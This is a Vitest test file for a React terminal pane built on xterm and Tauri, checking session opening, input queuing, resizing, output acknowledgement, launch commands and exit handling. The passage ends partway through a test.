// @vitest-environment jsdom

import { act, fireEvent, render, screen, waitFor, within } from "@testing-library/react";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import enWorkspace from "@/i18n/locales/en/workspace.json" with { type: "json" };
import { terminalSessionFor } from "@/lib/terminal-sessions";
import { toast } from "@/lib/toast";
import { TREE_DRAG_TYPE } from "@/lib/tree-drag";
import {
  EARLY_EXIT_MS,
  LAUNCH_INPUT_FALLBACK_MS,
  RESIZE_SETTLE_MS,
  TERMINAL_LINE_HEIGHT,
  TerminalPane,
  TITLE_THROTTLE_MS,
} from "./TerminalPane";

type TerminalMessage =
  | { event: "output"; data: string; bytes: number }
  | { event: "snapshot"; data: string; bytes: number }
  | { event: "exit"; code?: number | null; signal?: string | null }
  | { event: "activity"; busy: boolean; program: string | null }
  | { event: "input_error"; code?: string; message: string };

interface FakeTerminal {
  cols: number;
  rows: number;
  options: Record<string, unknown>;
  focus: ReturnType<typeof vi.fn>;
  open: ReturnType<typeof vi.fn>;
  loadAddon: ReturnType<typeof vi.fn>;
  write: ReturnType<typeof vi.fn>;
  writeln: ReturnType<typeof vi.fn>;
  reset: ReturnType<typeof vi.fn>;
  dispose: ReturnType<typeof vi.fn>;
  input: ReturnType<typeof vi.fn>;
  paste: ReturnType<typeof vi.fn>;
  clear: ReturnType<typeof vi.fn>;
  hasSelection: ReturnType<typeof vi.fn>;
  getSelection: ReturnType<typeof vi.fn>;
  clearSelection: ReturnType<typeof vi.fn>;
  dataHandler: ((data: string) => void) | null;
  scrollHandler: (() => void) | null;
  bellHandler: (() => void) | null;
  titleHandler: ((title: string) => void) | null;
  keyHandler: ((event: KeyboardEvent) => boolean) | null;
  keyListener: (() => void) | null;
  oscHandlers: Map<number, (data: string) => boolean>;
  registerLinkProvider: ReturnType<typeof vi.fn>;
  linkProviderDisposers: Array<ReturnType<typeof vi.fn>>;
}

const mocks = vi.hoisted(() => ({
  invoke: vi.fn(),
  channels: [] as Array<{ onmessage: ((message: TerminalMessage) => void) | null }>,
  resizeObservers: [] as Array<{
    callback: ResizeObserverCallback;
    disconnect: ReturnType<typeof vi.fn>;
  }>,
  fitAddons: [] as Array<{
    fit: ReturnType<typeof vi.fn>;
    proposeDimensions: ReturnType<typeof vi.fn>;
  }>,
  terminals: [] as FakeTerminal[],
  searchAddons: [] as Array<{ options: unknown; findNext: ReturnType<typeof vi.fn> }>,
  clipboard: vi.fn(async (_text: string) => {}),
  readClipboard: vi.fn(async () => ""),
  handoff: vi.fn(),
  platform: "linux" as "mac" | "windows" | "linux",
  reducedMotion: false,
  windowsPty: undefined as undefined | { backend: "conpty"; buildNumber?: number },
  windowsPtyOption: vi.fn(),
  linkTooltip: null as null | {
    hover: (info: { label: string; kind: "file" | "url" }, event: MouseEvent) => void;
    leave: () => void;
  },
  terminalColorThemes: {
    dark: {
      colors: {
        background: "#1e1e1e",
        foreground: "#f2f2f2",
        cursor: "#ffffff",
        cursorAccent: "#1e1e1e",
        selectionBackground: "#264f78",
        selectionForeground: "#ffffff",
        black: "#000000",
        red: "#cd3131",
        green: "#0dbc79",
        yellow: "#e5e510",
        blue: "#2472c8",
        magenta: "#bc3fbc",
        cyan: "#11a8cd",
        white: "#e5e5e5",
        brightBlack: "#666666",
        brightRed: "#f14c4c",
        brightGreen: "#23d18b",
        brightYellow: "#f5f543",
        brightBlue: "#3b8eea",
        brightMagenta: "#d670d6",
        brightCyan: "#29b8db",
        brightWhite: "#ffffff",
      },
    },
    light: {
      colors: {
        background: "#ffffff",
        foreground: "#1f2328",
        cursor: "#1f2328",
        cursorAccent: "#ffffff",
        selectionBackground: "#add6ff",
        selectionForeground: "#1f2328",
        black: "#000000",
        red: "#cd3131",
        green: "#00bc00",
        yellow: "#949800",
        blue: "#0451a5",
        magenta: "#bc05bc",
        cyan: "#0598bc",
        white: "#555555",
        brightBlack: "#666666",
        brightRed: "#cd3131",
        brightGreen: "#14ce14",
        brightYellow: "#b5ba00",
        brightBlue: "#0451a5",
        brightMagenta: "#bc05bc",
        brightCyan: "#0598bc",
        brightWhite: "#a5a5a5",
      },
    },
  },
  settings: {
    terminalOpen: true,
    setTerminalOpen: vi.fn(),
    terminalFontSize: 14,
    terminalFontFamily:
      'ui-monospace, "SFMono-Regular", "SF Mono", Menlo, Consolas, monospace',
    terminalFontWeight: 500,
    terminalFontWeightBold: 700,
    terminalCursorStyle: "block",
    terminalCursorBlink: true,
    terminalStartWithProject: true,
    terminalColorTheme: "dark",
    terminalBackground: "#1e1e1e",
    terminalForeground: "#f2f2f2",
    terminalCursorColor: "#ffffff",
    terminalShell: "auto",
    terminalShellPath: "",
    terminalShiftEnter: "newline",
    terminalCopyOnSelect: false,
    terminalOptionIsMeta: false,
    terminalScrollback: 5000,
    terminalConfirmClose: true,
  },
}));

vi.mock("@tauri-apps/api/core", () => ({
  Channel: class {
    onmessage: ((message: TerminalMessage) => void) | null = null;

    constructor() {
      mocks.channels.push(this);
    }
  },
  invoke: mocks.invoke,
}));

vi.mock("@xterm/xterm", () => ({
  Terminal: class {
    cols = 80;
    rows = 24;
    options: Record<string, unknown>;
    unicode = { activeVersion: "6" };
    element = document.createElement("div");
    focus = vi.fn();
    loadAddon = vi.fn();
    open = vi.fn();
    write = vi.fn((_data: string, done?: () => void) => done?.());
    writeln = vi.fn();
    reset = vi.fn();
    dispose = vi.fn();
    paste = vi.fn();
    clear = vi.fn();
    selectAll = vi.fn();
    scrollToBottom = vi.fn();
    textarea = document.createElement("textarea");
    modes = { mouseTrackingMode: "none" };
    hasSelection = vi.fn(() => false);
    getSelection = vi.fn(() => "");
    clearSelection = vi.fn();
    dataHandler: ((data: string) => void) | null = null;
    scrollHandler: (() => void) | null = null;
    bellHandler: (() => void) | null = null;
    titleHandler: ((title: string) => void) | null = null;
    keyHandler: ((event: KeyboardEvent) => boolean) | null = null;
    keyListener: (() => void) | null = null;
    oscHandlers = new Map<number, (data: string) => boolean>();
    buffer = { active: { baseY: 0, getLine: () => undefined } };
    linkProviderDisposers: Array<ReturnType<typeof vi.fn>> = [];
    input = vi.fn((data: string, _wasUserInput?: boolean) => this.dataHandler?.(data));
    onData = vi.fn((handler: (data: string) => void) => {
      this.dataHandler = handler;
      return { dispose: vi.fn() };
    });
    onScroll = vi.fn((handler: () => void) => {
      this.scrollHandler = handler;
      return { dispose: vi.fn() };
    });
    onKey = vi.fn((handler: () => void) => {
      this.keyListener = handler;
      return { dispose: vi.fn() };
    });
    onBell = vi.fn((handler: () => void) => {
      this.bellHandler = handler;
      return { dispose: vi.fn() };
    });
    onTitleChange = vi.fn((handler: (title: string) => void) => {
      this.titleHandler = handler;
      return { dispose: vi.fn() };
    });
    onSelectionChange = vi.fn(() => ({ dispose: vi.fn() }));
    onRender = vi.fn(() => ({ dispose: vi.fn() }));
    attachCustomKeyEventHandler = vi.fn((handler: (event: KeyboardEvent) => boolean) => {
      this.keyHandler = handler;
    });
    parser = {
      registerOscHandler: vi.fn((ident: number, handler: (data: string) => boolean) => {
        this.oscHandlers.set(ident, handler);
        return { dispose: vi.fn() };
      }),
    };
    registerLinkProvider = vi.fn(() => {
      const dispose = vi.fn();
      this.linkProviderDisposers.push(dispose);
      return { dispose };
    });

    constructor(options: Record<string, unknown>) {
      this.options = options;
      mocks.terminals.push(this as unknown as FakeTerminal);
    }
  },
}));

vi.mock("@xterm/addon-fit", () => ({
  FitAddon: class {
    fit = vi.fn();
    proposeDimensions = vi.fn(() => undefined);

    constructor() {
      mocks.fitAddons.push(this);
    }
  },
}));

vi.mock("@xterm/addon-unicode11", () => ({
  Unicode11Addon: class {},
}));

vi.mock("@xterm/addon-webgl", () => ({
  WebglAddon: class {
    onContextLoss = vi.fn();
    dispose = vi.fn();
  },
}));

vi.mock("@xterm/addon-search", () => ({
  SearchAddon: class {
    options: unknown;
    findNext = vi.fn(() => true);
    findPrevious = vi.fn(() => true);
    clearDecorations = vi.fn();
    onDidChangeResults = vi.fn(() => ({ dispose: vi.fn() }));

    constructor(options: unknown) {
      this.options = options;
      mocks.searchAddons.push(this);
    }
  },
}));

vi.mock("@/lib/reduced-motion", () => ({
  prefersReducedMotion: () => mocks.reducedMotion,
  useReducedMotion: () => mocks.reducedMotion,
}));

vi.mock("@/lib/terminal-platform", () => ({
  windowsPtyOption: (platform: string) => {
    mocks.windowsPtyOption(platform);
    return mocks.windowsPty;
  },
}));

vi.mock("@/lib/terminal-keys", async (importOriginal) => ({
  ...(await importOriginal<typeof import("@/lib/terminal-keys")>()),
  terminalPlatform: () => mocks.platform,
}));

vi.mock("./terminal-clipboard", () => ({ copyTerminalText: mocks.clipboard }));
vi.mock("@/lib/clipboard", () => ({ readClipboardText: mocks.readClipboard }));
vi.mock("@/features/assistant-handoff", () => ({ handoffToAssistant: mocks.handoff }));

vi.mock("./terminal-link-actions", () => ({
  createTerminalLinkActions: (
    _projectId: string,
    tooltip: NonNullable<typeof mocks.linkTooltip>,
  ) => {
    mocks.linkTooltip = tooltip;
    return { resolve: () => null, openFile: vi.fn(), openUrl: vi.fn(), ...tooltip };
  },
}));

vi.mock("@/store/settings", () => ({
  TERMINAL_COLOR_THEMES: mocks.terminalColorThemes,
  withTerminalGlyphFallbacks: (family: string) => `${family}, "Symbols Nerd Font Mono"`,
  useSettingsStore: Object.assign(
    (selector: (settings: typeof mocks.settings) => unknown) => selector(mocks.settings),
    { getState: () => mocks.settings },
  ),
}));

const OPENED = { id: "term-1", shell: "posix", shellId: "auto" };

function opened(id: string, shell = "posix", shellId = "auto") {
  return { id, shell, shellId };
}

function deferred<T>() {
  let resolve!: (value: T) => void;
  let reject!: (reason: unknown) => void;
  const promise = new Promise<T>((resolvePromise, rejectPromise) => {
    resolve = resolvePromise;
    reject = rejectPromise;
  });
  return { promise, resolve, reject };
}

function writes(): string[] {
  return mocks.invoke.mock.calls
    .filter(([command]) => command === "term_write")
    .map(([, payload]) => (payload as { data: string }).data);
}

function output(data: string, bytes = new TextEncoder().encode(data).length) {
  mocks.channels[0].onmessage?.({ event: "output", data, bytes });
}

async function waitForSession() {
  await waitFor(() => expect(screen.queryByTestId("dock-terminal-loading")).toBeNull());
}

function afterStartWindow() {
  const realNow = Date.now.bind(Date);
  vi.spyOn(Date, "now").mockImplementation(() => realNow() + EARLY_EXIT_MS);
}

function clockAt(time: number) {
  const clock = { now: time };
  vi.spyOn(Date, "now").mockImplementation(() => clock.now);
  return clock;
}

describe("TerminalPane", () => {
  beforeEach(() => {
    mocks.invoke.mockReset();
    mocks.invoke.mockImplementation((command: string) =>
      Promise.resolve(command === "term_open" ? OPENED : undefined),
    );
    mocks.channels.length = 0;
    mocks.terminals.length = 0;
    mocks.resizeObservers.length = 0;
    mocks.fitAddons.length = 0;
    mocks.searchAddons.length = 0;
    mocks.clipboard.mockClear();
    mocks.handoff.mockClear();
    mocks.readClipboard.mockReset().mockResolvedValue("");
    mocks.platform = "linux";
    mocks.reducedMotion = false;
    mocks.windowsPty = undefined;
    mocks.windowsPtyOption.mockClear();
    mocks.linkTooltip = null;
    mocks.settings.setTerminalOpen.mockReset();
    Object.assign(mocks.settings, {
      terminalOpen: true,
      terminalFontSize: 14,
      terminalFontFamily:
        'ui-monospace, "SFMono-Regular", "SF Mono", Menlo, Consolas, monospace',
      terminalFontWeight: 500,
      terminalFontWeightBold: 700,
      terminalCursorStyle: "block",
      terminalCursorBlink: true,
      terminalStartWithProject: true,
      terminalColorTheme: "dark",
      terminalBackground: "#1e1e1e",
      terminalForeground: "#f2f2f2",
      terminalCursorColor: "#ffffff",
      terminalShell: "auto",
      terminalShellPath: "",
      terminalShiftEnter: "newline",
      terminalCopyOnSelect: false,
      terminalOptionIsMeta: false,
      terminalScrollback: 5000,
      terminalConfirmClose: true,
    });
    vi.stubGlobal(
      "ResizeObserver",
      class {
        callback: ResizeObserverCallback;
        disconnect = vi.fn();

        constructor(callback: ResizeObserverCallback) {
          this.callback = callback;
          mocks.resizeObservers.push(this);
        }

        observe() {}
      },
    );
    vi.stubGlobal("requestAnimationFrame", (callback: FrameRequestCallback) => {
      callback(0);
      return 1;
    });
    vi.stubGlobal("cancelAnimationFrame", vi.fn());
  });

  afterEach(() => {
    vi.useRealTimers();
    vi.restoreAllMocks();
  });

  it("keeps the PTY alive across visibility changes", async () => {
    const { rerender, unmount } = render(<TerminalPane projectId="project-1" visible />);

    await waitFor(() => {
      expect(mocks.invoke).toHaveBeenCalledWith(
        "term_open",
        expect.objectContaining({ projectId: "project-1" }),
      );
    });

    rerender(<TerminalPane projectId="project-1" visible={false} />);
    rerender(<TerminalPane projectId="project-1" visible />);

    expect(mocks.invoke.mock.calls.filter(([command]) => command === "term_open")).toHaveLength(1);
    expect(mocks.invoke.mock.calls.filter(([command]) => command === "term_kill")).toHaveLength(0);

    unmount();

    await waitFor(() => {
      expect(mocks.invoke).toHaveBeenCalledWith("term_detach", {
        id: "term-1",
        projectId: "project-1",
        channel: undefined,
      });
    });
    expect(mocks.invoke.mock.calls.filter(([command]) => command === "term_kill")).toHaveLength(0);
  });

  it("reports a started session once, and nothing when the shell cannot start", async () => {
    const onStarted = vi.fn();
    const view = render(<TerminalPane projectId="project-1" visible onStarted={onStarted} />);
    await waitFor(() => expect(onStarted).toHaveBeenCalledTimes(1));
    view.unmount();

    const failed = vi.fn();
    mocks.invoke.mockImplementation((command: string) =>
      command === "term_open" ? Promise.reject(new Error("no shell")) : Promise.resolve(undefined),
    );
    render(<TerminalPane projectId="project-1" visible onStarted={failed} />);
    await waitFor(() =>
      expect(mocks.invoke).toHaveBeenCalledWith("term_open", expect.anything()),
    );
    await act(async () => {});
    expect(failed).not.toHaveBeenCalled();
  });

  it("focuses xterm after opening, connecting, becoming visible, and being clicked", async () => {
    const open = deferred<typeof OPENED>();
    mocks.invoke.mockImplementation((command: string) =>
      command === "term_open" ? open.promise : Promise.resolve(undefined),
    );
    const view = render(<TerminalPane projectId="project-1" visible />);
    const terminal = mocks.terminals[0];

    expect(terminal.focus).toHaveBeenCalled();
    terminal.focus.mockClear();
    open.resolve(OPENED);
    await waitFor(() => expect(terminal.focus).toHaveBeenCalled());

    terminal.focus.mockClear();
    view.rerender(<TerminalPane projectId="project-1" visible={false} />);
    view.rerender(<TerminalPane projectId="project-1" visible />);
    expect(terminal.focus).toHaveBeenCalled();

    terminal.focus.mockClear();
    fireEvent.mouseDown(screen.getByTestId("dock-terminal"));
    expect(terminal.focus).toHaveBeenCalledTimes(1);
  });

  it("resizes the pty to the fitted size when the dock is shown before term_open resolves", async () => {
    const open = deferred<typeof OPENED>();
    mocks.invoke.mockImplementation((command: string) =>
      command === "term_open" ? open.promise : Promise.resolve(undefined),
    );
    const view = render(<TerminalPane projectId="project-1" visible={false} />);
    await waitFor(() => expect(mocks.invoke).toHaveBeenCalledWith("term_open", expect.anything()));
    expect(mocks.invoke.mock.calls.filter(([command]) => command === "term_resize")).toHaveLength(0);

    view.rerender(<TerminalPane projectId="project-1" visible />);
    open.resolve(OPENED);

    await waitFor(() => {
      expect(mocks.invoke).toHaveBeenCalledWith("term_resize", {
        id: "term-1",
        projectId: "project-1",
        cols: mocks.terminals[0].cols,
        rows: mocks.terminals[0].rows,
      });
    });
  });

  it("forwards typed xterm data to the owning project terminal", async () => {
    render(<TerminalPane projectId="project-1" visible />);
    const terminal = mocks.terminals[0];
    await waitFor(() => expect(terminal.dataHandler).not.toBeNull());
    await waitForSession();

    terminal.dataHandler?.("printf ready\r");

    await waitFor(() => {
      expect(mocks.invoke).toHaveBeenCalledWith("term_write", {
        id: "term-1",
        projectId: "project-1",
        data: "printf ready\r",
      });
    });
  });

  it("queues xterm data sent before term_open resolves and flushes it in order", async () => {
    const open = deferred<typeof OPENED>();
    mocks.invoke.mockImplementation((command: string) =>
      command === "term_open" ? open.promise : Promise.resolve(undefined),
    );
    render(<TerminalPane projectId="project-1" visible />);
    const terminal = mocks.terminals[0];
    await waitFor(() => expect(terminal.dataHandler).not.toBeNull());
    await waitFor(() => {
      expect(mocks.invoke).toHaveBeenCalledWith("term_open", expect.anything());
    });

    terminal.dataHandler?.("\x1b[?1;2c");
    terminal.dataHandler?.("echo first\r");
    await Promise.resolve();
    expect(mocks.invoke).not.toHaveBeenCalledWith("term_write", expect.anything());

    open.resolve(OPENED);

    await waitFor(() => expect(writes()).toEqual(["\x1b[?1;2c", "echo first\r"]));
    expect(mocks.invoke).toHaveBeenCalledWith("term_write", {
      id: "term-1",
      projectId: "project-1",
      data: "\x1b[?1;2c",
    });
  });

  it("drops queued input when the pane is torn down before term_open resolves", async () => {
    const open = deferred<typeof OPENED>();
    mocks.invoke.mockImplementation((command: string) =>
      command === "term_open" ? open.promise : Promise.resolve(undefined),
    );
    const { unmount } = render(<TerminalPane projectId="project-1" visible />);
    const terminal = mocks.terminals[0];
    await waitFor(() => expect(mocks.invoke).toHaveBeenCalledWith("term_open", expect.anything()));

    terminal.dataHandler?.("\x1b[?1;2c");
    unmount();
    open.resolve(OPENED);

    await waitFor(() => {
      expect(mocks.invoke).toHaveBeenCalledWith("term_kill", {
        id: "term-1",
        projectId: "project-1",
      });
    });
    expect(mocks.invoke).not.toHaveBeenCalledWith("term_write", expect.anything());
  });

  it("types queued text after terminal replies and the first output, once, without pressing Enter", async () => {
    const open = deferred<typeof OPENED>();
    mocks.invoke.mockImplementation((command: string) =>
      command === "term_open" ? open.promise : Promise.resolve(undefined),
    );
    const onTyped = vi.fn();
    const typed = { text: "npm test", seq: 1 };
    const view = render(<TerminalPane projectId="project-1" visible typed={typed} onTyped={onTyped} />);
    const terminal = mocks.terminals[0];
    await waitFor(() => expect(terminal.dataHandler).not.toBeNull());
    await waitFor(() => {
      expect(mocks.invoke).toHaveBeenCalledWith("term_open", expect.anything());
    });
    terminal.dataHandler?.("\x1b[?1;2c");
    await Promise.resolve();
    expect(mocks.invoke).not.toHaveBeenCalledWith("term_write", expect.anything());

    open.resolve(OPENED);
    await waitFor(() => expect(writes()).toEqual(["\x1b[?1;2c"]));

    act(() => output("prompt$ "));
    await waitFor(() => expect(writes()).toEqual(["\x1b[?1;2c", "npm test"]));
    expect(onTyped).toHaveBeenCalledWith(1);
    act(() => output("more"));
    view.rerender(<TerminalPane projectId="project-1" visible={false} typed={typed} onTyped={onTyped} />);
    view.rerender(<TerminalPane projectId="project-1" visible typed={typed} onTyped={onTyped} />);
    expect(writes()).toHaveLength(2);
    view.rerender(<TerminalPane projectId="project-1" visible typed={{ text: "ls", seq: 2 }} onTyped={onTyped} />);
    await waitFor(() => expect(writes()).toEqual(["\x1b[?1;2c", "npm test", "ls"]));
  });

  it("replaces the text it typed last while it still waits at the prompt untouched, and adds to it once a key was pressed", async () => {
    mocks.invoke.mockImplementation((command: string) => Promise.resolve(command === "term_open" ? OPENED : undefined));
    const view = render(<TerminalPane projectId="project-1" visible typed={{ text: "npm test", seq: 1 }} />);
    const terminal = mocks.terminals[0] as (typeof mocks.terminals)[number] & { buffer: { active: unknown } };
    let line = "";
    terminal.buffer.active = {
      baseY: 0,
      cursorY: 0,
      get cursorX() {
        return line.length;
      },
      getLine: (row: number) =>
        row === 0 ? { isWrapped: false, translateToString: (_trim: boolean, from = 0, to?: number) => line.slice(from, to) } : undefined,
    };
    await waitFor(() => expect(mocks.channels).toHaveLength(1));
    act(() => output("prompt$ "));
    await waitFor(() => expect(writes()).toEqual(["npm test"]));

    line = "prompt$ npm test";
    view.rerender(<TerminalPane projectId="project-1" visible typed={{ text: "make → all", seq: 2 }} />);
    await waitFor(() => expect(writes()).toEqual(["npm test", `${"\x7f".repeat(8)}make → all`]));

    line = "prompt$ make → all";
    view.rerender(<TerminalPane projectId="project-1" visible typed={{ text: "pwd", seq: 3 }} />);
    await waitFor(() => expect(writes()).toHaveLength(3));
    expect(writes()[2]).toBe(`${"\x7f".repeat(10)}pwd`);

    line = "prompt$ pwd";
    act(() => terminal.keyListener?.());
    view.rerender(<TerminalPane projectId="project-1" visible typed={{ text: "ls", seq: 4 }} />);
    await waitFor(() => expect(writes()).toHaveLength(4));
    expect(writes()[3]).toBe("ls");

    line = "prompt$ pwdls x";
    view.rerender(<TerminalPane projectId="project-1" visible typed={{ text: "date", seq: 5 }} />);
    await waitFor(() => expect(writes()).toHaveLength(5));
    expect(writes()[4]).toBe("date");
  });

  it("types the launch command once, after the first output is parsed, quoted for the shell", async () => {
    mocks.invoke.mockImplementation((command: string) =>
      Promise.resolve(command === "term_open" ? opened("term-1", "powershell", "pwsh") : undefined),
    );
    render(
      <TerminalPane
        projectId="project-1"
        visible
        launch={{ command: "C:\\Program Files\\Claude\\claude.exe", args: ["login"] }}
      />,
    );
    await waitFor(() => expect(mocks.channels).toHaveLength(1));
    const terminal = mocks.terminals[0];
    terminal.write.mockImplementation((data: string, done?: () => void) => {
      // Like xterm: the DA1 reply comes out while parsing, before the callback.
      if (data === "\x1b[c") terminal.dataHandler?.("\x1b[?1;2c");
      done?.();
    });
    expect(writes()).toEqual([]);

    await waitForSession();
    act(() => output("\x1b[c", 3));

    await waitFor(() =>
      expect(writes()).toEqual(["\x1b[?1;2c", "& 'C:\\Program Files\\Claude\\claude.exe' login\r"]),
    );
    act(() => output("PS> "));
    expect(writes()).toHaveLength(2);
  });

  it("types the launch command after a quiet start once the fallback fires", async () => {
    vi.useFakeTimers();
    render(<TerminalPane projectId="project-1" visible launch={{ command: "/usr/bin/pi", args: ["login"] }} />);
    await act(async () => {
      await vi.advanceTimersByTimeAsync(0);
    });
    expect(writes()).toEqual([]);

    await act(async () => {
      await vi.advanceTimersByTimeAsync(LAUNCH_INPUT_FALLBACK_MS - 1);
    });
    expect(writes()).toEqual([]);
    await act(async () => {
      await vi.advanceTimersByTimeAsync(1);
    });
    expect(writes()).toEqual(["/usr/bin/pi login\r"]);
  });

  it("opens the shell with the tab's folder, env and the shell setting", async () => {
    Object.assign(mocks.settings, { terminalShell: "gitBash", terminalShellPath: "" });
    render(<TerminalPane projectId="project-1" visible cwd="chapters" env={{ FOO: "1" }} />);
    await waitFor(() =>
      expect(mocks.invoke).toHaveBeenCalledWith(
        "term_open",
        expect.objectContaining({
          options: { cwd: "chapters", env: { FOO: "1" }, shell: { id: "gitBash", path: "" } },
        }),
      ),
    );
  });

  it("starts a launched command in the default shell when the setting is WSL", async () => {
    Object.assign(mocks.settings, { terminalShell: "wsl", terminalShellPath: "" });
    render(<TerminalPane projectId="project-1" visible launch={{ command: "pi", args: [] }} />);
    await waitFor(() =>
      expect(mocks.invoke).toHaveBeenCalledWith(
        "term_open",
        expect.objectContaining({ options: expect.objectContaining({ shell: { id: "auto" } }) }),
      ),
    );
  });

  it("keeps WSL for a plain terminal", async () => {
    Object.assign(mocks.settings, { terminalShell: "wsl", terminalShellPath: "" });
    render(<TerminalPane projectId="project-1" visible />);
    await waitFor(() =>
      expect(mocks.invoke).toHaveBeenCalledWith(
        "term_open",
        expect.objectContaining({ options: expect.objectContaining({ shell: { id: "wsl", path: "" } }) }),
      ),
    );
  });

  it("writes output to a hidden terminal right away and never opens it while hidden", async () => {
    render(<TerminalPane projectId="project-1" visible={false} />);
    await waitFor(() => expect(mocks.invoke).toHaveBeenCalledWith("term_open", expect.anything()));
    act(() => output("prompt$ ", 8));
    expect(mocks.terminals[0].write).toHaveBeenCalledWith("prompt$ ", expect.any(Function));
    expect(mocks.terminals[0].open).not.toHaveBeenCalled();
  });

  it("parks an opened pane at its last size instead of collapsing it", () => {
    const rect = vi.spyOn(Element.prototype, "getBoundingClientRect").mockReturnValue({
      width: 800,
      height: 300,
      top: 0,
      left: 0,
      right: 800,
      bottom: 300,
      x: 0,
      y: 0,
      toJSON: () => ({}),
    } as DOMRect);
    try {
      const view = render(<TerminalPane projectId="project-1" visible active />);
      view.rerender(<TerminalPane projectId="project-1" visible={false} active />);
      const pane = screen.getByTestId("dock-terminal");
      expect(pane.className).toContain("invisible");
      expect(pane.className).toContain("absolute");
      expect(pane.className).not.toContain("h-0");
      expect(pane.style.width).toBe("800px");
      expect(pane.style.height).toBe("300px");
      expect(pane).toHaveAttribute("inert");
      expect(pane).toHaveAttribute("aria-hidden", "true");

      view.rerender(<TerminalPane projectId="project-1" visible active />);
      expect(pane.className).not.toContain("invisible");
      expect(pane).not.toHaveAttribute("inert");
      expect(pane.style.width).toBe("");
    } finally {
      rect.mockRestore();
    }
  });

  it("keeps writing to a parked pane and opens xterm only once", async () => {
    const view = render(<TerminalPane projectId="project-1" visible />);
    await waitForSession();
    view.rerender(<TerminalPane projectId="project-1" visible={false} />);

    act(() => output("while parked"));
    expect(mocks.terminals[0].write).toHaveBeenCalledWith("while parked", expect.any(Function));
    view.rerender(<TerminalPane projectId="project-1" visible />);
    act(() => output("shown again"));

    expect(mocks.terminals[0].write).toHaveBeenCalledTimes(2);
    expect(mocks.terminals[0].open).toHaveBeenCalledTimes(1);
  });

  it("acknowledges output only after xterm parsed it", async () => {
    render(<TerminalPane projectId="project-1" visible />);
    await waitForSession();
    const terminal = mocks.terminals[0];
    const held: Array<() => void> = [];
    terminal.write.mockImplementation((_data: string, done?: () => void) => {
      if (done) held.push(done);
    });
    const chunk = "x".repeat(65536);

    act(() => {
      for (let count = 0; count < 3; count += 1) output(chunk, 65536);
    });
    expect(mocks.invoke).not.toHaveBeenCalledWith("term_ack", expect.anything());

    act(() => {
      for (const done of held.splice(0)) done();
    });
    await waitFor(() =>
      expect(mocks.invoke).toHaveBeenCalledWith("term_ack", { id: "term-1", projectId: "project-1", bytes: 131072 }),
    );
    expect(mocks.invoke.mock.calls.filter(([command]) => command === "term_ack")).toHaveLength(1);
  });

  it("holds acknowledgements for output that arrived before the session id", async () => {
    const open = deferred<typeof OPENED>();
    mocks.invoke.mockImplementation((command: string) =>
      command === "term_open" ? open.promise : Promise.resolve(undefined),
    );
    render(<TerminalPane projectId="project-1" visible />);
    await waitFor(() => expect(mocks.channels).toHaveLength(1));

    act(() => {
      output("y".repeat(98304), 98304);
      output("y".repeat(98304), 98304);
    });
    expect(mocks.invoke).not.toHaveBeenCalledWith("term_ack", expect.anything());

    await act(async () => {
      open.resolve(OPENED);
    });
    await waitFor(() =>
      expect(mocks.invoke).toHaveBeenCalledWith("term_ack", { id: "term-1", projectId: "project-1", bytes: 196608 }),
    );
    expect(mocks.invoke.mock.calls.filter(([command]) => command === "term_ack")).toHaveLength(1);
  });

  it("passes windowsPty only on Windows and applies scrollback and Option as Meta", () => {
    mocks.platform = "windows";
    mocks.windowsPty = { backend: "conpty", buildNumber: 22631 };
    Object.assign(mocks.settings, { terminalScrollback: 25000, terminalOptionIsMeta: true });
    const windows = render(<TerminalPane projectId="project-1" visible />);
    expect(mocks.windowsPtyOption).toHaveBeenCalledWith("windows");
    expect(mocks.terminals[0].options).toMatchObject({
      windowsPty: { backend: "conpty", buildNumber: 22631 },
      scrollback: 25000,
      macOptionIsMeta: false,
    });
    windows.unmount();

    mocks.platform = "mac";
    mocks.windowsPty = undefined;
    const mac = render(<TerminalPane projectId="project-1" visible />);
    expect(mocks.terminals[1].options.windowsPty).toBeUndefined();
    expect(mocks.terminals[1].options.macOptionIsMeta).toBe(true);

    Object.assign(mocks.settings, { terminalScrollback: 1000, terminalOptionIsMeta: false });
    mac.rerender(<TerminalPane projectId="project-1" visible />);
    expect(mocks.terminals[1].options).toMatchObject({ scrollback: 1000, macOptionIsMeta: false });
    expect(mocks.terminals).toHaveLength(2);
  });

  it("registers the tab's session and forgets it on dispose", async () => {
    const view = render(<TerminalPane projectId="project-1" tabId="terminal-1" visible />);
    await waitFor(() =>
      expect(terminalSessionFor("terminal-1")).toEqual({ projectId: "project-1", sessionId: "term-1" }),
    );
    view.unmount();
    expect(terminalSessionFor("terminal-1")).toBeUndefined();
  });

  it("does not write a title into the terminal", async () => {
    render(<TerminalPane projectId="project-1" visible />);
    await waitForSession();
    const titles = mocks.terminals[0].write.mock.calls.filter(([data]) => String(data).startsWith("\x1b]2;"));
    expect(titles).toEqual([]);
  });

  it("closes and disposes an exited session without accepting later input or resize", async () => {
    const onExit = vi.fn();
    render(<TerminalPane projectId="project-1" visible onExit={onExit} />);
    const terminal = mocks.terminals[0];
    await waitFor(() => {
      expect(mocks.invoke.mock.calls.filter(([command]) => command === "term_open")).toHaveLength(1);
    });
    const observer = mocks.resizeObservers[0];
    await waitForSession();
    afterStartWindow();

    output("ready\r\n");
    expect(terminal.write).toHaveBeenCalledWith("ready\r\n", expect.any(Function));
    mocks.channels[0].onmessage?.({ event: "exit" });

    await waitFor(() => {
      expect(onExit).toHaveBeenCalledTimes(1);
      expect(terminal.dispose).toHaveBeenCalledTimes(1);
    });
    expect(mocks.settings.setTerminalOpen).not.toHaveBeenCalled();
    mocks.invoke.mockClear();

    terminal.dataHandler?.("after exit");
    observer.callback([], observer as unknown as ResizeObserver);

    await Promise.resolve();
    expect(mocks.invoke).not.toHaveBeenCalledWith("term_write", expect.anything());
    expect(mocks.invoke).not.toHaveBeenCalledWith("term_resize", expect.anything());
  });

  it("stays stopped after exit instead of restarting when shown again", async () => {
    let opens = 0;
    mocks.invoke.mockImplementation((command: string) => {
      if (command === "term_open") {
        opens += 1;
        return Promise.resolve(opened(`term-${opens}`));
      }
      return Promise.resolve(undefined);
    });
    const onExit = vi.fn();
    const view = render(<TerminalPane projectId="project-1" visible onExit={onExit} />);
    await waitFor(() => expect(opens).toBe(1));
    await waitForSession();
    afterStartWindow();

    mocks.channels[0].onmessage?.({ event: "exit" });
    await waitFor(() => expect(mocks.terminals[0].dispose).toHaveBeenCalledTimes(1));
    expect(onExit).toHaveBeenCalledTimes(1);
    view.rerender(<TerminalPane projectId="project-1" visible={false} onExit={onExit} />);
    view.rerender(<TerminalPane projectId="project-1" visible onExit={onExit} />);
    await Promise.resolve();

